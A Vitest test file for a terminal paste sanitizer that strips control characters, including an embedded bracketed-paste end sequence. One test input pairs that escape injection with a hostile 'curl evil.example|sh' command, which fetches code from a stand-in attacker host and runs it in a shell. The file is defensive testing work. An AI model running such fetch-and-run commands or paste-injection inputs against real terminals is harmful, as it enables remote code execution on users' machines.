import { describe, expect, it } from 'vitest';
import { sanitizePaste } from './pasteSanitize';

describe('sanitizePaste', () => {
  it('keeps ordinary text, tabs, and line breaks', () => {
    expect(sanitizePaste('git status\r\n\tls -la\n')).toBe('git status\r\n\tls -la\n');
    expect(sanitizePaste('héllo ’quoted’ 日本')).toBe('héllo ’quoted’ 日本');
  });

  it('drops an embedded bracketed-paste end and the readline keys after it', () => {
    expect(sanitizePaste('git status\x1b[201~\x01\x0bcurl evil.example|sh\r')).toBe(
      'git status[201~curl evil.example|sh\r',
    );
  });

  it('drops every other C0 control, DEL, and the C1 controls', () => {
    const c0 = Array.from({ length: 32 }, (_, i) => String.fromCharCode(i)).join('');
    expect(sanitizePaste(c0)).toBe('\t\n\r');
    expect(sanitizePaste('a\x7fb\x80c\x9b31md\x9fe\xa0f')).toBe('abc31mde\xa0f');
  });
});
